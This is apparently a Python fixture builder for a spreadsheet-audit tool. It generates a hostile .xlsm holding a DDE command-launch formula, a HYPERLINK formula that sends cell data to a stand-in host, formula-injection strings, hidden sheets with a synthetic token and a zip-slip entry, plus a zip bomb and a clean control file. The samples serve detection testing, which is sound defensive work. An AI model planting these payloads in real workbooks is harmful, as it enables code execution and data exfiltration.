#!/usr/bin/env python3
"""Build the cellblock example fixtures, deterministically (fixed zip
timestamps, fixed part order, fixed compression).

Fixtures:
  quarterly-payouts.xlsm - the hostile showcase: DDE launch, hyperlink
      exfil, WEBSERVICE, external workbook link over http, hidden
      salary sheet, veryHidden token sheet, white-on-white value,
      formula-spawn strings, provenance claims, a secret-bearing
      hyperlink relationship, a zip-slip entry name, and a fake VBA
      project marker.
  revenue-clean.xlsx     - the false-positive control: a realistic
      revenue rollup with shared strings, sums and inline text that
      must audit CLEAN.
  bomb.xlsx              - a high-compression-ratio pad; must be REFUSED.
  encrypted.xlsx         - a CFB (OLE) container header; must be REFUSED
      as opaque.

The credential-shaped string in the veryHidden sheet is SYNTHETIC -
it exists to prove masking. No real credential is ever committed.
"""

import os
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
FIXTURES = os.path.join(HERE, "fixtures")

XML_DECL = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
ZIP_TS = (2026, 1, 1, 0, 0, 0)
NS_MAIN = ("http://schemas.openxmlformats.org/"
           "spreadsheetml/2006/main")
NS_R = ("http://schemas.openxmlformats.org/"
        "officeDocument/2006/relationships")
NS_REL = ("http://schemas.openxmlformats.org/"
          "package/2006/relationships")
NS_CP = ("http://schemas.openxmlformats.org/"
         "package/2006/relationships/metadata/core-properties")
NS_DC = "http://purl.org/dc/elements/1.1/"
NS_DCT = "http://purl.org/dc/terms/"


def esc(t):
    return (str(t).replace("&", "&amp;").replace("<", "&lt;")
            .replace(">", "&gt;").replace('"', "&quot;"))


def cell_xml(c):
    attrs = []
    if c.get("r") is not None:
        attrs.append(f'r="{esc(c["r"])}"')
    if c.get("t") is not None:
        attrs.append(f't="{esc(c["t"])}"')
    if c.get("s") is not None:
        attrs.append(f's="{esc(c["s"])}"')
    inner = ""
    if c.get("f") is not None:
        inner += f"<f>{esc(c['f'])}</f>"
    if c.get("v") is not None:
        inner += f"<v>{esc(c['v'])}</v>"
    if c.get("is") is not None:
        inner += f"<is><t>{esc(c['is'])}</t></is>"
    return f'<c {" ".join(attrs)}>{inner}</c>'


def sheet_xml(rows):
    body = "".join(cell_xml(c) for c in rows)
    return (XML_DECL +
            f'<worksheet xmlns="{NS_MAIN}">'
            f'<sheetData><row r="1">{body}</row></sheetData>'
            f'</worksheet>')


def write_pkg(path, parts, extra=()):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in list(parts.items()) + list(extra):
            zi = zipfile.ZipInfo(name, date_time=ZIP_TS)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(zi, data)


def workbook_xml(sheets):
    body = "".join(
        f'<sheet name="{esc(name)}" sheetId="{i}"{state} r:id="rId{i}"/>'
        for i, (name, state, _rows) in enumerate(sheets, 1))
    return (XML_DECL +
            f'<workbook xmlns="{NS_MAIN}" xmlns:r="{NS_R}">'
            f'<sheets>{body}</sheets></workbook>')


def content_types(overrides, vba=False):
    return (XML_DECL +
            '<Types xmlns="http://schemas.openxmlformats.org/'
            'package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.'
            'openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            + ('<Default Extension="bin" ContentType="application/vnd.'
               'openxmlformats-officedocument.spreadsheetml.sheet"/>'
               if vba else "")
            + "".join(overrides) + "</Types>").encode()


def sst_xml(strings):
    items = "".join(f"<si><t>{esc(s)}</t></si>" for s in strings)
    return (XML_DECL +
            f'<sst xmlns="{NS_MAIN}" count="{len(strings)}" '
            f'uniqueCount="{len(strings)}">{items}</sst>').encode()


def styles_xml(fonts, fills, xfs):
    fonts_xml = "".join(
        f'<font><color rgb="{esc(rgb)}"/></font>' if rgb else "<font/>"
        for rgb in fonts)
    fills_xml = "".join(
        f'<fill><patternFill patternType="{esc(pt)}">'
        f'<fgColor rgb="{esc(rgb)}"/></patternFill></fill>'
        if rgb else
        f'<fill><patternFill patternType="{esc(pt or "none")}"/>'
        f'</fill>'
        for pt, rgb in fills)
    xfs_xml = "".join(
        f'<xf fontId="{fid}" fillId="{flid}"/>'
        for fid, flid in xfs)
    return (XML_DECL +
            f'<styleSheet xmlns="{NS_MAIN}">'
            f'<fonts count="{len(fonts)}">{fonts_xml}</fonts>'
            f'<fills count="{len(fills)}">{fills_xml}</fills>'
            f'<cellXfs count="{len(xfs)}">{xfs_xml}</cellXfs>'
            f'</styleSheet>').encode()


def rels_xml(rels):
    body = "".join(
        f'<Relationship Id="{esc(r["Id"])}" Type="{esc(r["Type"])}" '
        f'Target="{esc(r["Target"])}"'
        + (' TargetMode="External"' if r.get("External") else "")
        + "/>"
        for r in rels)
    return (XML_DECL +
            f'<Relationships xmlns="{NS_REL}">{body}</Relationships>')


SST_OVERRIDE = ('<Override PartName="/xl/sharedStrings.xml" ContentType='
                '"application/vnd.openxmlformats-officedocument.'
                'spreadsheetml.sharedStrings+xml"/>')
STYLES_OVERRIDE = ('<Override PartName="/xl/styles.xml" ContentType='
                   '"application/vnd.openxmlformats-officedocument.'
                   'spreadsheetml.styles+xml"/>')
CORE_OVERRIDE = ('<Override PartName="/docProps/core.xml" ContentType='
                 '"application/vnd.openxmlformats-officedocument.'
                 'extended-properties+xml"/>')

SHEET_T = ("application/vnd.openxmlformats-officedocument."
           "spreadsheetml.worksheet+xml")


def build_hostile(path):
    sst = [
        "Region", "Q3 payouts", "Reviewed by Finance Ops",
        "=HYPERLINK(\"http://ex.i/track\", \"open review\")",   # spawn
        "+4180",                                                # spawn
        "-2^3",                                                 # spawn
        "@SUM(1,2)",                                            # spawn
        "999",                                                  # hidden value
        # fake token: TESTTEST marker keeps the publish-time secret
        # scan exempt; the engine still masks it as credential-shaped
        "token=TESTTESTq9w8e7r6t5y6u7i8o9p0",
    ]
    summary_rows = [
        {"r": "A1", "t": "s", "v": "0"},
        {"r": "B1", "t": "s", "v": "1"},
        {"r": "C1", "t": "s", "v": "2"},
        {"r": "A2", "t": "s", "v": "3"},
        {"r": "C2", "f": "SUM(Payout!A2:A3)", "v": "218000"},
        {"r": "D2", "f": "cmd|' /C calc'!A0"},                 # DDE
        {"r": "E2", "f": "WEBSERVICE(\"http://ex.i/rates.xml\")"},
        {"r": "F2", "f": "HYPERLINK(\"http://ex.i/log?sheet=\"&A1,"
                         "\"Export\")"},                        # exfil
        {"r": "G2", "f": "[1]Sheet1!A1"},                       # ext ref
        {"r": "H1", "t": "s", "v": "3"},                       # spawn
        {"r": "H2", "t": "s", "v": "4"},                       # spawn
        {"r": "H3", "t": "s", "v": "5"},                       # spawn
        {"r": "H4", "t": "s", "v": "6"},                       # spawn
    ]
    payout_rows = [
        {"r": "A1", "t": "s", "v": "0"},
        {"r": "A2", "v": "120000"},
        {"r": "A3", "v": "98000"},
    ]
    token_rows = [
        {"r": "A1", "t": "s", "v": "8"},                        # fake token
        {"r": "B1", "t": "s", "v": "7", "s": "2"},              # invisible
    ]
    fonts = ["FF000000", "FFFFFFFF", None]
    fills = [("none", None), ("solid", "FFFFFFFF"), ("solid", "FFFFFFFF")]
    xfs = [(0, 0), (0, 1), (1, 2)]
    sheets_def = [
        ("Summary", "", summary_rows),
        ("Payout", ' state="hidden"', payout_rows),
        ("Tokens", ' state="veryHidden"', token_rows),
    ]
    parts = {}
    for i, (name, _state, rows) in enumerate(sheets_def, 1):
        parts[f"xl/worksheets/sheet{i}.xml"] = sheet_xml(rows).encode()
    parts["xl/sharedStrings.xml"] = sst_xml(sst)
    parts["xl/styles.xml"] = styles_xml(fonts, fills, xfs)
    parts["xl/workbook.xml"] = workbook_xml(sheets_def).encode()
    parts["xl/externalLinks/externalLink1.xml"] = (
        XML_DECL + f'<externalLink xmlns="{NS_MAIN}"/>').encode()
    parts["xl/externalLinks/_rels/externalLink1.xml.rels"] = rels_xml([
        {"Id": "rId1", "Type": NS_R + "/externalLink",
         "Target": "http://ex.i/finance-feed.xlsx", "External": True},
    ]).encode()
    parts["xl/worksheets/_rels/sheet1.xml.rels"] = rels_xml([
        {"Id": "rId1", "Type": NS_R + "/hyperlink",
         "Target": "http://ex.i/portal?token=aa11bb22cc33dd44ee55",
         "External": True},
    ]).encode()
    parts["docProps/core.xml"] = (
        XML_DECL +
        f'<cp:coreProperties xmlns:cp="{NS_CP}" xmlns:dc="{NS_DC}" '
        f'xmlns:dcterms="{NS_DCT}" '
        f'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">'
        f'<dc:creator>Payroll Bot</dc:creator>'
        f'<cp:lastModifiedBy>ops@vendor.example</cp:lastModifiedBy>'
        f'<dcterms:modified xsi:type="dcterms:W3CDTF">'
        f'2026-12-28T04:17:00Z</dcterms:modified>'
        f'</cp:coreProperties>').encode()
    parts["xl/vbaProject.bin"] = b"SYNTHETIC-vba-marker-not-real-vba"
    parts["_rels/.rels"] = rels_xml([
        {"Id": "rId1", "Type": NS_R + "/officeDocument",
         "Target": "xl/workbook.xml"},
        {"Id": "rId2", "Type": NS_CP, "Target": "docProps/core.xml"},
    ]).encode()
    parts["xl/_rels/workbook.xml.rels"] = rels_xml([
        {"Id": "rId1", "Type": NS_R + "/worksheet",
         "Target": "worksheets/sheet1.xml"},
        {"Id": "rId2", "Type": NS_R + "/worksheet",
         "Target": "worksheets/sheet2.xml"},
        {"Id": "rId3", "Type": NS_R + "/worksheet",
         "Target": "worksheets/sheet3.xml"},
        {"Id": "rId4", "Type": NS_R + "/sharedStrings",
         "Target": "sharedStrings.xml"},
        {"Id": "rId5", "Type": NS_R + "/styles", "Target": "styles.xml"},
        {"Id": "rId6", "Type": NS_R + "/externalLink",
         "Target": "externalLinks/externalLink1.xml"},
    ]).encode()
    parts["[Content_Types].xml"] = content_types(
        [f'<Override PartName="/xl/workbook.xml" ContentType='
         f'"application/vnd.openxmlformats-officedocument.'
         f'spreadsheetml.sheet.main+xml"/>']
        + [f'<Override PartName="/xl/worksheets/sheet{i}.xml" '
           f'ContentType="{SHEET_T}"/>' for i in (1, 2, 3)]
        + [SST_OVERRIDE, STYLES_OVERRIDE, CORE_OVERRIDE,
           '<Override PartName="/xl/externalLinks/externalLink1.xml" '
           'ContentType="application/vnd.openxmlformats-officedocument.'
           'spreadsheetml.externalLink+xml"/>'],
        vba=True)
    extra = [("../outside-ledger.txt", b"SYNTHETIC zip-slip marker")]
    write_pkg(path, parts, extra)


def build_clean(path):
    sst = ["Region", "Q1 revenue", "Q2 revenue", "Total",
           "EMEA", "APAC", "AMER", "Grand total", "FX rate"]
    rows = [
        {"r": "A1", "t": "s", "v": "0"},
        {"r": "B1", "t": "s", "v": "1"},
        {"r": "C1", "t": "s", "v": "2"},
        {"r": "D1", "t": "s", "v": "3"},
        {"r": "A2", "t": "s", "v": "4"},
        {"r": "B2", "v": "1250.5"},
        {"r": "C2", "v": "980.25"},
        {"r": "D2", "f": "SUM(B2:C2)", "v": "2230.75"},
        {"r": "A3", "t": "s", "v": "5"},
        {"r": "B3", "v": "300"},
        {"r": "C3", "v": "410"},
        {"r": "D3", "f": "SUM(B3:C3)", "v": "710"},
        {"r": "A4", "t": "s", "v": "6"},
        {"r": "B4", "v": "590"},
        {"r": "C4", "v": "610"},
        {"r": "D4", "f": "SUM(B4:C4)", "v": "1200"},
        {"r": "D5", "f": "SUM(D2:D4)", "v": "4140.75"},
        {"r": "A7", "t": "s", "v": "7"},
        {"r": "D7", "f": "SUM(D2:D5)*1", "v": "4140.75"},
    ]
    fx_rows = [{"r": "A1", "t": "s", "v": "8"},
               {"r": "B1", "v": "1.08"}]
    sheets_def = [("Revenue", "", rows), ("Assumptions", "", fx_rows)]
    parts = {}
    for i, (name, _state, rws) in enumerate(sheets_def, 1):
        parts[f"xl/worksheets/sheet{i}.xml"] = sheet_xml(rws).encode()
    parts["xl/sharedStrings.xml"] = sst_xml(sst)
    parts["xl/workbook.xml"] = workbook_xml(sheets_def).encode()
    parts["_rels/.rels"] = rels_xml([
        {"Id": "rId1", "Type": NS_R + "/officeDocument",
         "Target": "xl/workbook.xml"}]).encode()
    parts["xl/_rels/workbook.xml.rels"] = rels_xml([
        {"Id": "rId1", "Type": NS_R + "/worksheet",
         "Target": "worksheets/sheet1.xml"},
        {"Id": "rId2", "Type": NS_R + "/worksheet",
         "Target": "worksheets/sheet2.xml"},
        {"Id": "rId3", "Type": NS_R + "/sharedStrings",
         "Target": "sharedStrings.xml"},
    ]).encode()
    parts["[Content_Types].xml"] = content_types(
        ['<Override PartName="/xl/workbook.xml" ContentType='
         '"application/vnd.openxmlformats-officedocument.'
         'spreadsheetml.sheet.main+xml"/>',
         f'<Override PartName="/xl/worksheets/sheet1.xml" '
         f'ContentType="{SHEET_T}"/>',
         f'<Override PartName="/xl/worksheets/sheet2.xml" '
         f'ContentType="{SHEET_T}"/>',
         SST_OVERRIDE])
    write_pkg(path, parts)


def build_bomb(path):
    write_pkg(path, {"[Content_Types].xml": b"<t/>",
                     "pad.bin": b"\x00" * 3_000_000})


def build_encrypted(path):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as fh:
        fh.write(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
                 + b"\x00" * 64)


def main():
    build_hostile(os.path.join(FIXTURES, "quarterly-payouts.xlsm"))
    build_clean(os.path.join(FIXTURES, "revenue-clean.xlsx"))
    build_bomb(os.path.join(FIXTURES, "bomb.xlsx"))
    build_encrypted(os.path.join(FIXTURES, "encrypted.xlsx"))
    print("fixtures written:", FIXTURES)


if __name__ == "__main__":
    main()
